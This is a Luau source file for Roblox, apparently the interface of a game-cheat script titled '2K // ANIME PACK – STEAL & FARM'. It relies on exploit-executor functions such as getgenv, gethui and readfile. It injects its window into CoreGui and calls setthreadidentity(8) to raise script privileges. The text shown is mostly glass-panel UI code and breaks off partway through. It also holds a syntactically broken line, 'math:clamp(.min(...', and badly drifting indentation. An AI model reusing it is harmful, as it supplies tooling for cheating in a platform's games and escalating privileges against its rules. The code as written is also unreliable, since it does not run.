repeat task.wait() until game:IsLoaded()

local UI, mainMaid, CONFIG, Themes, buildColorSequence, accentCallbacks, blurEffect, allSurfaces, currentTheme, currentColorSequence = (function()
    -- ==============================================================================
    -- NANTACHAI SHOP// Shattered Prism Glass UI System for Roblox (Luau)
    -- ==============================================================================

    local genv = (getgenv and getgenv()) or _G
    if genv.__TwoKPrism then
        pcall(function()
            genv.__TwoKPrism:Destroy()
        end)
        genv.__TwoKPrism = nil
    end

    local CoreGui = game:GetService("CoreGui")
    local Players = game:GetService("Players")
    local RunService = game:GetService("RunService")
    local TweenService = game:GetService("TweenService")
    local UserInputService = game:GetService("UserInputService")
    local Lighting = game:GetService("Lighting")
    local StatsService = game:GetService("Stats")
    local HttpService = game:GetService("HttpService")
    local guiInset = game:GetService("GuiService"):GetGuiInset()

    local localPlayer = Players.LocalPlayer or Players.PlayerAdded:Wait()
    local PlayerGui = localPlayer:FindFirstChildOfClass("PlayerGui") or localPlayer:WaitForChild("PlayerGui", 10)

    pcall(function()
        for _, child in ipairs(CoreGui:GetChildren()) do
            if child.Name == "TwoKPrism" and child:IsA("ScreenGui") then
                child:Destroy()
            end
        end
    end)

    if PlayerGui then
        pcall(function()
            for _, child in ipairs(PlayerGui:GetChildren()) do
                if child.Name == "TwoKPrism" and child:IsA("ScreenGui") then
                    child:Destroy()
                end
            end
        end)
    end

    pcall(function()
        local oldBlur = Lighting:FindFirstChild("TwoKPrismFrost")
        if oldBlur then
            oldBlur:Destroy()
        end
    end)

    -- ------------------------------------------------------------------------------
    -- Maid Utility
    -- ------------------------------------------------------------------------------
    local Maid = {}
    Maid.__index = Maid

    function Maid.new()
        return setmetatable({ _tasks = {} }, Maid)
    end

    function Maid:GiveTask(taskItem)
        table.insert(self._tasks, taskItem)
        return taskItem
    end

    function Maid:DoCleaning()
        for i = #self._tasks, 1, -1 do
            local taskItem = self._tasks[i]
            self._tasks[i] = nil
            if typeof(taskItem) == "RBXScriptConnection" then
                taskItem:Disconnect()
            elseif typeof(taskItem) == "Instance" then
                    taskItem:Destroy()
                elseif typeof(taskItem) == "function" then
                        pcall(taskItem)
                    elseif typeof(taskItem) == "thread" then
                            pcall(task.cancel, taskItem)
                        elseif typeof(taskItem) == "table" and type(taskItem.Destroy) == "function" then
                                pcall(function()
                                    taskItem:Destroy()
                                end)
                            end
                        end
                    end

                    function Maid:Destroy()
                        self:DoCleaning()
                    end

                    local mainMaid = Maid.new()

                    -- ------------------------------------------------------------------------------
                    -- Parent Selection & ScreenGui Initialization
                    -- ------------------------------------------------------------------------------
                    local targetParent = nil
                    if gethui then
                        local okH, h = pcall(gethui)
                        if okH and typeof(h) == "Instance" then
                            targetParent = h
                        end
                    end

                    if not targetParent then
                        local canCoreGui = pcall(function()
                            local testProbe = Instance.new("Folder")
                            testProbe.Parent = CoreGui
                            testProbe:Destroy()
                            targetParent = CoreGui
                        end)
                        if not canCoreGui or not targetParent then
                            targetParent = PlayerGui
                        end
                    end

                    local screenGui = Instance.new("ScreenGui")
                    screenGui.Name = "TwoKPrism"
                    screenGui.IgnoreGuiInset = true
                    screenGui.ResetOnSpawn = false
                    screenGui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
                    screenGui.DisplayOrder = 9999
                    screenGui.Parent = targetParent
                    mainMaid:GiveTask(screenGui)

                    local camera = workspace.CurrentCamera

                    local blurEffect = Instance.new("BlurEffect")
                    blurEffect.Name = "TwoKPrismFrost"
                    blurEffect.Size = 0
                    blurEffect.Parent = Lighting
                    mainMaid:GiveTask(blurEffect)

                    -- ------------------------------------------------------------------------------
                    -- Themes and Palette Configuration
                    -- ------------------------------------------------------------------------------
                    local SAVE_FOLDER = "2KPrism"
                    local SAVE_PATH = SAVE_FOLDER .. "/steal_anime_pack.json"

                    local saved = {}
                    pcall(function()
                        if isfile and isfile(SAVE_PATH) then
                            saved = HttpService:JSONDecode(readfile(SAVE_PATH))
                        end
                    end)

                    local CONFIG = {
                        Title = "2K // ANIME PACK",
                        Sub = "STEAL & FARM",
                        Theme = "Amethyst",
                        ToggleKey = Enum.KeyCode.RightControl,
                    }

                    local Themes = {
                        Amethyst = {
                            C1 = Color3.fromRGB(190, 125, 255),
                            C2 = Color3.fromRGB(130, 110, 255),
                            C3 = Color3.fromRGB(255, 110, 210),
                        },
                        Ice = {
                            C1 = Color3.fromRGB(120, 230, 255),
                            C2 = Color3.fromRGB(165, 135, 255),
                            C3 = Color3.fromRGB(255, 135, 205),
                        },
                        Aurora = {
                            C1 = Color3.fromRGB(90, 255, 190),
                            C2 = Color3.fromRGB(90, 190, 255),
                            C3 = Color3.fromRGB(170, 120, 255),
                        },
                        Ember = {
                            C1 = Color3.fromRGB(255, 190, 90),
                            C2 = Color3.fromRGB(255, 110, 110),
                            C3 = Color3.fromRGB(255, 90, 190),
                        },
                        Magma = {
                            C1 = Color3.fromRGB(255, 110, 60),
                            C2 = Color3.fromRGB(255, 65, 95),
                            C3 = Color3.fromRGB(255, 190, 75),
                        },
                        Toxic = {
                            C1 = Color3.fromRGB(120, 255, 120),
                            C2 = Color3.fromRGB(70, 225, 190),
                            C3 = Color3.fromRGB(195, 255, 90),
                        },
                        Mono = {
                            C1 = Color3.fromRGB(255, 255, 255),
                            C2 = Color3.fromRGB(190, 205, 225),
                            C3 = Color3.fromRGB(255, 255, 255),
                        },
                    }

                    local function buildColorSequence(theme)
                        return ColorSequence.new({
                            ColorSequenceKeypoint.new(0, theme.C1),
                            ColorSequenceKeypoint.new(0.5, theme.C2),
                            ColorSequenceKeypoint.new(1, theme.C3),
                        })
                    end

                    local UI = {
                        Visible = false,
                        Frost = tonumber(saved.Frost) or 6,
                        TintAlpha = tonumber(saved.TintAlpha) or 0.18,
                        Parallax = saved.Parallax ~= false,
                        ToggleKey = (type(saved.ToggleKey) == "string" and Enum.KeyCode:FromName(saved.ToggleKey)) or CONFIG.ToggleKey,
                        CurrentThemeName = Themes[saved.Theme] and saved.Theme or (Themes[CONFIG.Theme] and CONFIG.Theme or "Ice"),
                    }

                    local currentTheme = Themes[UI.CurrentThemeName] or Themes.Ice

                    local saveQueued = false
                    local containerPos = Vector2.new(tonumber(saved.PosX) or 0, tonumber(saved.PosY) or 0)
                    local orbPos = Vector2.new(tonumber(saved.OrbX) or 74, tonumber(saved.OrbY) or 190)

                    local function saveSettings()
                        if saveQueued or not writefile then
                            return end
                            saveQueued = true
                            task.delay(0.5, function()
                                saveQueued = false
                                pcall(function()
                                    if makefolder and isfolder and not isfolder(SAVE_FOLDER) then
                                        makefolder(SAVE_FOLDER)
                                    end
                                    writefile(SAVE_PATH, HttpService:JSONEncode({
                                        Theme = UI.CurrentThemeName,
                                        Frost = UI.Frost,
                                        TintAlpha = UI.TintAlpha,
                                        Parallax = UI.Parallax,
                                        ToggleKey = UI.ToggleKey.Name,
                                        PosX = containerPos.X,
                                        PosY = containerPos.Y,
                                        OrbX = orbPos.X,
                                        OrbY = orbPos.Y,
                                    }))
                                end)
                            end)
                        end
                        local currentColorSequence = buildColorSequence(currentTheme)
                        local accentCallbacks = {}

                        local function RegisterAccent(callback)
                            table.insert(accentCallbacks, callback)
                            pcall(callback, currentTheme, currentColorSequence)
                            return function()
                                local at = table.find(accentCallbacks, callback)
                                if at then
                                    table.remove(accentCallbacks, at) end
                                end
                            end

                            function UI:SetAccent(themeName)
                                local selected = Themes[themeName]
                                if not selected then
                                    return end
                                    UI.CurrentThemeName = themeName
                                    currentTheme = selected
                                    currentColorSequence = buildColorSequence(selected)
                                    for _, cb in ipairs(accentCallbacks) do
                                        pcall(cb, currentTheme, currentColorSequence)
                                    end
                                    saveSettings()
                                end

                                local function safeSpawn(fn, ...)
                                    if type(fn) ~= "function" then
                                        return end
                                        local params = { ... }
                                        task.spawn(function()
                                        local success, result = pcall(fn, unpack(params))
                                        if not success then
                                        warn("[2K PRISM Error]: " .. tostring(result))
                                        end
                                        end)
                                    end

                                    -- ------------------------------------------------------------------------------
                                    -- Glass Slab Generator
                                    -- ------------------------------------------------------------------------------
                                    local allSlabs = {}
                                    local allSurfaces = {}

                                    local function makeGlass(parent, opts)
                                        opts = opts or {}
                                        local radius = opts.Radius or 10

                                        local root = Instance.new("Frame")
                                        root.Name = "SlabRoot"
                                        root.Size = opts.Size or UDim2.fromOffset(100, 100)
                                        root.Position = opts.Position or UDim2.fromOffset(0, 0)
                                        root.BackgroundTransparency = 1
                                        root.ClipsDescendants = false
                                        root.Parent = parent

                                        local slabScale = Instance.new("UIScale")
                                        slabScale.Scale = 1
                                        slabScale.Parent = root

                                        local surface = Instance.new("Frame")
                                        surface.Name = "Surface"
                                        surface.Size = UDim2.new(1, 0, 1, 0)
                                        surface.Position = UDim2.new(0, 0, 0, 0)
                                        surface.BackgroundColor3 = Color3.fromRGB(13, 17, 27)
                                        surface.BackgroundTransparency = UI.TintAlpha
                                        surface.BorderSizePixel = 0
                                        surface.Active = true -- sinks clicks so they never reach the game behind the glass
                                        surface.Parent = root

                                        local surfaceCorner = Instance.new("UICorner")
                                        surfaceCorner.CornerRadius = UDim.new(0, radius)
                                        surfaceCorner.Parent = surface

                                        local noise = Instance.new("ImageLabel")
                                        noise.Name = "Noise"
                                        noise.Size = UDim2.new(1, 0, 1, 0)
                                        noise.Position = UDim2.new(0, 0, 0, 0)
                                        noise.BackgroundTransparency = 1
                                        noise.Image = "rbxassetid://9968344227"
                                        noise.ScaleType = Enum.ScaleType.Tile
                                        noise.TileSize = UDim2.fromOffset(128, 128)
                                        noise.ImageTransparency = 0.93
                                        noise.Parent = surface

                                        local noiseCorner = Instance.new("UICorner")
                                        noiseCorner.CornerRadius = UDim.new(0, radius)
                                        noiseCorner.Parent = noise

                                        local sheen = Instance.new("Frame")
                                        sheen.Name = "Sheen"
                                        sheen.Size = UDim2.new(1, 0, 1, 0)
                                        sheen.Position = UDim2.new(0, 0, 0, 0)
                                        sheen.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        sheen.BackgroundTransparency = 0
                                        sheen.BorderSizePixel = 0
                                        sheen.Parent = surface

                                        local sheenCorner = Instance.new("UICorner")
                                        sheenCorner.CornerRadius = UDim.new(0, radius)
                                        sheenCorner.Parent = sheen

                                        local sheenGrad = Instance.new("UIGradient")
                                        sheenGrad.Rotation = 75
                                        sheenGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 0.86),
                                        NumberSequenceKeypoint.new(0.45, 0.97),
                                        NumberSequenceKeypoint.new(1, 1),
                                        })
                                        sheenGrad.Parent = sheen

                                        local specular = Instance.new("Frame")
                                        specular.Name = "Specular"
                                        specular.Size = UDim2.new(1, 0, 1, 0)
                                        specular.Position = UDim2.new(0, 0, 0, 0)
                                        specular.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        specular.BackgroundTransparency = 0
                                        specular.BorderSizePixel = 0
                                        specular.Parent = surface

                                        local specularCorner = Instance.new("UICorner")
                                        specularCorner.CornerRadius = UDim.new(0, radius)
                                        specularCorner.Parent = specular

                                        local specularGrad = Instance.new("UIGradient")
                                        specularGrad.Rotation = 115
                                        specularGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 1),
                                        NumberSequenceKeypoint.new(0.42, 1),
                                        NumberSequenceKeypoint.new(0.50, 0.70),
                                        NumberSequenceKeypoint.new(0.58, 1),
                                        NumberSequenceKeypoint.new(1, 1),
                                        })
                                        specularGrad.Parent = specular

                                        local rim = Instance.new("Frame")
                                        rim.Name = "Rim"
                                        rim.Size = UDim2.new(1, 0, 1, 0)
                                        rim.Position = UDim2.new(0, 0, 0, 0)
                                        rim.BackgroundTransparency = 1
                                        rim.Parent = root

                                        local rimCorner = Instance.new("UICorner")
                                        rimCorner.CornerRadius = UDim.new(0, radius)
                                        rimCorner.Parent = rim

                                        local rimStroke = Instance.new("UIStroke")
                                        rimStroke.Thickness = 1.2
                                        rimStroke.Color = Color3.fromRGB(255, 255, 255)
                                        rimStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        rimStroke.Parent = rim

                                        local rimGrad = Instance.new("UIGradient")
                                        rimGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 0.05),
                                        NumberSequenceKeypoint.new(0.35, 0.75),
                                        NumberSequenceKeypoint.new(0.65, 0.90),
                                        NumberSequenceKeypoint.new(1, 0.45),
                                        })
                                        rimGrad.Parent = rimStroke

                                        local fringeGrads = {}
                                        local fringeStrokes = {}
                                        local fringeOffsets = { Vector2.new(1, 1), Vector2.new(-1, -1) }

                                        for idx, offsetVec in ipairs(fringeOffsets) do
                                        local fringeFrame = Instance.new("Frame")
                                        fringeFrame.Name = "Fringe_" .. idx
                                        fringeFrame.Size = UDim2.new(1, 0, 1, 0)
                                        fringeFrame.Position = UDim2.fromOffset(offsetVec.X, offsetVec.Y)
                                        fringeFrame.BackgroundTransparency = 1
                                        fringeFrame.Parent = root

                                        local fringeCorner = Instance.new("UICorner")
                                        fringeCorner.CornerRadius = UDim.new(0, radius)
                                        fringeCorner.Parent = fringeFrame

                                        local fringeStroke = Instance.new("UIStroke")
                                        fringeStroke.Thickness = 1
                                        fringeStroke.Transparency = 0.72
                                        fringeStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        fringeStroke.Color = (idx == 1 and currentTheme.C1) or currentTheme.C3
                                        fringeStroke.Parent = fringeFrame

                                        local fGrad = Instance.new("UIGradient")
                                        fGrad.Transparency = NumberSequence.new({
                                        NumberSequenceKeypoint.new(0, 0.05),
                                        NumberSequenceKeypoint.new(0.35, 0.75),
                                        NumberSequenceKeypoint.new(0.65, 0.90),
                                        NumberSequenceKeypoint.new(1, 0.45),
                                        })
                                        fGrad.Parent = fringeStroke

                                        table.insert(fringeGrads, fGrad)
                                        table.insert(fringeStrokes, fringeStroke)
                                        end

                                        local unregisterFringe = RegisterAccent(function(theme)
                                        if fringeStrokes[1] then
                                        fringeStrokes[1].Color = theme.C1 end
                                        if fringeStrokes[2] then
                                        fringeStrokes[2].Color = theme.C3 end
                                        end)

                                        local inner = Instance.new("Frame")
                                        inner.Name = "Inner"
                                        inner.Position = UDim2.fromOffset(1, 1)
                                        inner.Size = UDim2.new(1, -2, 1, -2)
                                        inner.BackgroundTransparency = 1
                                        inner.Parent = root

                                        local innerCorner = Instance.new("UICorner")
                                        innerCorner.CornerRadius = UDim.new(0, math.max(0, radius - 1))
                                        innerCorner.Parent = inner

                                        local innerStroke = Instance.new("UIStroke")
                                        innerStroke.Thickness = 1
                                        innerStroke.Color = Color3.fromRGB(255, 255, 255)
                                        innerStroke.Transparency = 0.93
                                        innerStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        innerStroke.Parent = inner

                                        local content = Instance.new("Frame")
                                        content.Name = "Content"
                                        content.Size = UDim2.new(1, 0, 1, 0)
                                        content.Position = UDim2.new(0, 0, 0, 0)
                                        content.BackgroundTransparency = 1
                                        content.Visible = false
                                        content.Parent = root

                                        local slab = {
                                        Root = root,
                                        Scale = slabScale,
                                        Surface = surface,
                                        Content = content,
                                        Rim = rimGrad,
                                        RimStroke = rimStroke,
                                        Fringe = fringeGrads,
                                        FringeStrokes = fringeStrokes,
                                        Specular = specularGrad,
                                        Layers = { noise, sheen, specular },
                                        InnerStroke = innerStroke,
                                        Unaccent = unregisterFringe,
                                        Locked = true,
                                        Sweeping = false,
                                        Blend = 0,
                                        Depth = opts.Depth or 0,
                                        Lag = opts.Lag or 0,
                                        Base = opts.Position or UDim2.fromOffset(0, 0),
                                        Follow = Vector2.new(0, 0),
                                        LastOffset = Vector2.new(9999, 9999),
                                        }

                                        if opts.Track ~= false then
                                        table.insert(allSlabs, slab)
                                        end
                                        table.insert(allSurfaces, surface)
                                        return slab
                                        end

                                        -- ------------------------------------------------------------------------------
                                        -- UI Layout Construction
                                        -- ------------------------------------------------------------------------------
                                        local container = Instance.new("Frame")
                                        container.Name = "Container"
                                        container.Size = UDim2.fromOffset(680, 440)
                                        container.AnchorPoint = Vector2.new(0.5, 0.5)
                                        container.Position = UDim2.new(0.5, 0, 0.5, 0)
                                        container.BackgroundTransparency = 1
                                        container.ClipsDescendants = false
                                        container.Parent = screenGui

                                        local containerScale = Instance.new("UIScale")
                                        containerScale.Scale = 1
                                        containerScale.Parent = container

                                        local function updateViewportScaling()
                                        local vp = camera and camera.ViewportSize or Vector2.new(1280, 720)
                                        local calculated = math:clamp(.min(vp.X / 1280, vp.Y / 720), 0.70, 1.15)
                                        containerScale.Scale = calculated
                                        end

                                        mainMaid:GiveTask(camera:GetPropertyChangedSignal("ViewportSize"):Connect(updateViewportScaling))
                                        updateViewportScaling()

                                        local splinterLayer = Instance.new("Folder")
                                        splinterLayer.Name = "SplinterLayer"
                                        splinterLayer.Parent = screenGui

                                        local toastContainer = Instance.new("Frame")
                                        toastContainer.Name = "ToastStack"
                                        toastContainer.Size = UDim2.fromOffset(280, 440)
                                        toastContainer.AnchorPoint = Vector2.new(1, 1)
                                        toastContainer.Position = UDim2.new(1, -20, 1, -20)
                                        toastContainer.BackgroundTransparency = 1
                                        toastContainer.ClipsDescendants = false
                                        toastContainer.Parent = screenGui

                                        local topSlab = makeGlass(container, {
                                        Size = UDim2.fromOffset(680, 62),
                                        Position = UDim2.fromOffset(0, 0),
                                        Radius = 10,
                                        Depth = 2,
                                        Lag = 0.32,
                                        })

                                        local dockSlab = makeGlass(container, {
                                        Size = UDim2.fromOffset(112, 370),
                                        Position = UDim2.fromOffset(0, 70),
                                        Radius = 10,
                                        Depth = 4,
                                        Lag = 0.22,
                                        })

                                        local mainSlab = makeGlass(container, {
                                        Size = UDim2.fromOffset(560, 330),
                                        Position = UDim2.fromOffset(120, 70),
                                        Radius = 10,
                                        Depth = 3,
                                        Lag = 0.27,
                                        })

                                        local statusSlab = makeGlass(container, {
                                        Size = UDim2.fromOffset(560, 32),
                                        Position = UDim2.fromOffset(120, 408),
                                        Radius = 8,
                                        Depth = 3,
                                        Lag = 0.17,
                                        })

                                        -- ------------------------------------------------------------------------------
                                        -- Geometry Helpers
                                        -- ------------------------------------------------------------------------------
                                        local function makePrismMark(parent, size, pos)
                                        local wrapper = Instance.new("Frame")
                                        wrapper.Name = "PrismMark"
                                        wrapper.Size = size or UDim2.fromOffset(26, 26)
                                        wrapper.Position = pos or UDim2.fromOffset(0, 0)
                                        wrapper.BackgroundTransparency = 1
                                        wrapper.Parent = parent

                                        local diamond1 = Instance.new("Frame")
                                        diamond1.Size = UDim2.fromOffset(15, 15)
                                        diamond1.AnchorPoint = Vector2.new(0.5, 0.5)
                                        diamond1.Position = UDim2.new(0.40, 0, 0.50, 0)
                                        diamond1.Rotation = 45
                                        diamond1.BackgroundTransparency = 1
                                        diamond1.Parent = wrapper

                                        local d1Corner = Instance.new("UICorner")
                                        d1Corner.CornerRadius = UDim.new(0, 2)
                                        d1Corner.Parent = diamond1

                                        local d1Stroke = Instance.new("UIStroke")
                                        d1Stroke.Thickness = 1.2
                                        d1Stroke.Color = currentTheme.C1
                                        d1Stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        d1Stroke.Parent = diamond1

                                        local diamond2 = Instance.new("Frame")
                                        diamond2.Size = UDim2.fromOffset(12, 12)
                                        diamond2.AnchorPoint = Vector2.new(0.5, 0.5)
                                        diamond2.Position = UDim2.new(0.60, 0, 0.50, 0)
                                        diamond2.Rotation = 45
                                        diamond2.BackgroundTransparency = 1
                                        diamond2.Parent = wrapper

                                        local d2Corner = Instance.new("UICorner")
                                        d2Corner.CornerRadius = UDim.new(0, 2)
                                        d2Corner.Parent = diamond2

                                        local d2Stroke = Instance.new("UIStroke")
                                        d2Stroke.Thickness = 1.2
                                        d2Stroke.Color = currentTheme.C2
                                        d2Stroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border
                                        d2Stroke.Parent = diamond2

                                        RegisterAccent(function(theme)
                                        d1Stroke.Color = theme.C1
                                        d2Stroke.Color = theme.C2
                                        end)

                                        return wrapper
                                        end

                                        -- ------------------------------------------------------------------------------
                                        -- TOP Slab Elements & Drag Mechanism
                                        -- ------------------------------------------------------------------------------
                                        makePrismMark(topSlab.Content, UDim2.fromOffset(26, 26), UDim2.fromOffset(16, 18))

                                        local titleLabel = Instance.new("TextLabel")
                                        titleLabel.Name = "Title"
                                        titleLabel.AnchorPoint = Vector2.new(0, 0.5)
                                        titleLabel.Size = UDim2.fromOffset(240, 26)
                                        titleLabel.Position = UDim2.new(0, 50, 0.5, 0)
                                        titleLabel.BackgroundTransparency = 1
                                        titleLabel.Font = Enum.Font.GothamBlack
                                        titleLabel.Text = CONFIG.Title
                                        titleLabel.TextSize = 18
                                        titleLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
                                        titleLabel.TextXAlignment = Enum.TextXAlignment.Left
                                        titleLabel.Parent = topSlab.Content

                                        local titleGrad = Instance.new("UIGradient")
                                        titleGrad.Color = currentColorSequence
                                        titleGrad.Parent = titleLabel
                                        RegisterAccent(function(_, seq)
                                        titleGrad.Color = seq
                                        end)

                                        local rightControls = Instance.new("Frame")
                                        rightControls.Name = "RightControls"
                                        rightControls.Size = UDim2.fromOffset(260, 36)
                                        rightControls.AnchorPoint = Vector2.new(1, 0.5)
                                        rightControls.Position = UDim2.new(1, -12, 0.5, 0)
                                        rightControls.BackgroundTransparency = 1
                                        rightControls.Parent = topSlab.Content

                                        local rightLayout = Instance.new("UIListLayout")
                                        rightLayout.FillDirection = Enum.FillDirection.Horizontal
                                        rightLayout.HorizontalAlignment = Enum.HorizontalAlignment.Right
                                        rightLayout.VerticalAlignment = Enum.VerticalAlignment.Center
                                        rightLayout.SortOrder = Enum.SortOrder.LayoutOrder
                                        rightLayout.Padding = UDim.new(0, 8)
                                        rightLayout.Parent = rightControls

                                        local function makeChip(name, initialText, order)
                                        local chip = Instance.new("Frame")
                                        chip.Name = name
                                        chip.Size = UDim2.fromOffset(68, 24)
                                        chip.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        chip.BackgroundTransparency = 0.95
                                        chip.LayoutOrder = order
                                        chip.Parent = rightControls

                                        local chipCorner = Instance.new("UICorner")
                                        chipCorner.CornerRadius = UDim.new(0, 6)
                                        chipCorner.Parent = chip

                                        local chipStroke = Instance.new("UIStroke")
                                        chipStroke.Thickness = 1
                                        chipStroke.Color = Color3.fromRGB(255, 255, 255)
                                        chipStroke.Transparency = 0.90
                                        chipStroke.Parent = chip

                                        local chipLabel = Instance.new("TextLabel")
                                        chipLabel.Name = "Label"
                                        chipLabel.Size = UDim2.new(1, 0, 1, 0)
                                        chipLabel.BackgroundTransparency = 1
                                        chipLabel.Font = Enum.Font.GothamBold
                                        chipLabel.Text = initialText
                                        chipLabel.TextSize = 11
                                        chipLabel.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        chipLabel.Parent = chip

                                        return chipLabel
                                        end

                                        local fpsChip = makeChip("FPSChip", "FPS 060", 1)
                                        local pingChip = makeChip("PingChip", "PING 00", 2)

                                        local function makeTopButton(textChar, order, onClick)
                                        local btn = Instance.new("TextButton")
                                        btn.Name = "Button_" .. textChar
                                        btn.Size = UDim2.fromOffset(26, 26)
                                        btn.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        btn.BackgroundTransparency = 0.95
                                        btn.Font = Enum.Font.GothamBold
                                        btn.Text = textChar
                                        btn.TextSize = 13
                                        btn.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        btn.AutoButtonColor = false
                                        btn.LayoutOrder = order
                                        btn.Parent = rightControls

                                        local btnCorner = Instance.new("UICorner")
                                        btnCorner.CornerRadius = UDim.new(0, 6)
                                        btnCorner.Parent = btn

                                        local btnStroke = Instance.new("UIStroke")
                                        btnStroke.Thickness = 1
                                        btnStroke.Color = Color3.fromRGB(255, 255, 255)
                                        btnStroke.Transparency = 0.90
                                        btnStroke.Parent = btn

                                        btn.MouseEnter:Connect(function()
                                        TweenService:Create(btn, TweenInfo.new(0.15), { BackgroundTransparency = 0.88, TextColor3 = Color3.fromRGB(236, 243, 255) }):Play()
                                        end)

                                        btn.MouseLeave:Connect(function()
                                        TweenService:Create(btn, TweenInfo.new(0.15), { BackgroundTransparency = 0.95, TextColor3 = Color3.fromRGB(186, 198, 220) }):Play()
                                        end)

                                        btn.MouseButton1Click:Connect(function()
                                        safeSpawn(onClick)
                                        end)

                                        return btn
                                        end

                                        makeTopButton("-", 3, function()
                                        UI:Toggle(false)
                                        end)

                                        makeTopButton("x", 4, function()
                                        UI:Destroy()
                                        end)

                                        -- Container Drag Logic via TOP slab
                                        local function clampContainer(wanted)
                                        local vp = camera.ViewportSize
                                        local s = containerScale.Scale
                                        local halfW, halfH = 340 * s, 220 * s
                                        return Vector2.new(
                                        math.clamp(wanted.X, -vp.X / 2 - halfW + 90, vp.X / 2 + halfW - 90),
                                        math.clamp(wanted.Y, -vp.Y / 2 + halfH, vp.Y / 2 + halfH - 62 * s)
                                        )
                                        end

                                        containerPos = clampContainer(containerPos)
                                        container.Position = UDim2.new(0.5, containerPos.X, 0.5, containerPos.Y)
                                        for _, slab in ipairs(allSlabs) do
                                        slab.Follow = containerPos
                                        end

                                        local isDraggingContainer = false
                                        local dragOrigin = Vector2.new(0, 0)
                                        local containerOrigin = Vector2.new(0, 0)

                                        topSlab.Surface.InputBegan:Connect(function(input)
                                        if input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch then
                                        isDraggingContainer = true
                                        dragOrigin = Vector2.new(input.Position.X, input.Position.Y)
                                        containerOrigin = containerPos
                                        end
                                        end)

                                        mainMaid:GiveTask(UserInputService.InputChanged:Connect(function(input)
                                        if isDraggingContainer and (input.UserInputType == Enum.UserInputType.MouseMovement or input.UserInputType == Enum.UserInputType.Touch) then
                                        local currentMouse = Vector2.new(input.Position.X, input.Position.Y)
                                        containerPos = clampContainer(containerOrigin + (currentMouse - dragOrigin))
                                        container.Position = UDim2.new(0.5, containerPos.X, 0.5, containerPos.Y)
                                        end
                                        end))

                                        mainMaid:GiveTask(UserInputService.InputEnded:Connect(function(input)
                                        if isDraggingContainer and (input.UserInputType == Enum.UserInputType.MouseButton1 or input.UserInputType == Enum.UserInputType.Touch) then
                                        isDraggingContainer = false
                                        saveSettings()
                                        end
                                        end))

                                        -- ------------------------------------------------------------------------------
                                        -- DOCK Slab & Lens Mechanism
                                        -- ------------------------------------------------------------------------------
                                        local dockLens = Instance.new("Frame")
                                        dockLens.Name = "DockLens"
                                        dockLens.Size = UDim2.new(1, -16, 0, 30)
                                        dockLens.Position = UDim2.fromOffset(8, 14)
                                        dockLens.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
                                        dockLens.BackgroundTransparency = 0.94
                                        dockLens.Parent = dockSlab.Content

                                        local lensCorner = Instance.new("UICorner")
                                        lensCorner.CornerRadius = UDim.new(0, 6)
                                        lensCorner.Parent = dockLens

                                        local lensStroke = Instance.new("UIStroke")
                                        lensStroke.Thickness = 1.2
                                        lensStroke.Color = currentTheme.C1
                                        lensStroke.Transparency = 0.35
                                        lensStroke.Parent = dockLens

                                        RegisterAccent(function(theme)
                                        lensStroke.Color = theme.C1
                                        end)

                                        local sessionStart = os.clock()

                                        local dockPlayer = Instance.new("TextLabel")
                                        dockPlayer.Name = "DockPlayer"
                                        dockPlayer.AnchorPoint = Vector2.new(0, 1)
                                        dockPlayer.Position = UDim2.new(0, 10, 1, -28)
                                        dockPlayer.Size = UDim2.new(1, -20, 0, 16)
                                        dockPlayer.BackgroundTransparency = 1
                                        dockPlayer.Font = Enum.Font.GothamBold
                                        dockPlayer.Text = localPlayer and localPlayer.DisplayName or ""
                                        dockPlayer.TextSize = 12
                                        dockPlayer.TextColor3 = Color3.fromRGB(236, 243, 255)
                                        dockPlayer.TextXAlignment = Enum.TextXAlignment.Left
                                        dockPlayer.TextTruncate = Enum.TextTruncate.AtEnd
                                        dockPlayer.Parent = dockSlab.Content

                                        local dockClock = Instance.new("TextLabel")
                                        dockClock.Name = "DockClock"
                                        dockClock.AnchorPoint = Vector2.new(0, 1)
                                        dockClock.Position = UDim2.new(0, 10, 1, -10)
                                        dockClock.Size = UDim2.new(1, -20, 0, 16)
                                        dockClock.BackgroundTransparency = 1
                                        dockClock.Font = Enum.Font.GothamBold
                                        dockClock.Text = "00:00:00"
                                        dockClock.TextSize = 11
                                        dockClock.TextColor3 = currentTheme.C1
                                        dockClock.TextXAlignment = Enum.TextXAlignment.Left
                                        dockClock.Parent = dockSlab.Content
                                        RegisterAccent(function(theme)
                                        dockClock.TextColor3 = theme.C1
                                        end)

                                        local tabButtonsList = {}
                                        local registeredTabs = {}
                                        local activeTab = nil

                                        -- ------------------------------------------------------------------------------
                                        -- STATUS Slab Elements
                                        -- ------------------------------------------------------------------------------
                                        local statusLabel = Instance.new("TextLabel")
                                        statusLabel.Name = "StatusText"
                                        statusLabel.Size = UDim2.new(0.65, 0, 1, 0)
                                        statusLabel.Position = UDim2.fromOffset(14, 0)
                                        statusLabel.BackgroundTransparency = 1
                                        statusLabel.Font = Enum.Font.GothamBold
                                        statusLabel.Text = "IDLE"
                                        statusLabel.TextSize = 12
                                        statusLabel.TextTruncate = Enum.TextTruncate.AtEnd
                                        statusLabel.TextColor3 = Color3.fromRGB(186, 198, 220)
                                        statusLabel.TextXAlignment = Enum.TextXAlignment.Left
                                        statusLabel.Parent = statusSlab.Content

                                        function UI:SetStatus(message)
                                        pcall(function()
                                        if setthreadidentity then
                                        setthreadidentity(8)
                                    elseif setidentity then
                                        setidentity(8)
                                    elseif set_thread_identity then
                                        set_thread_identity(8)
                                        end
                                        statusLabel.Text = tostring(message)
                                        end)
                                        end

                                        local activeCounterFrame = Instance.new("Frame")
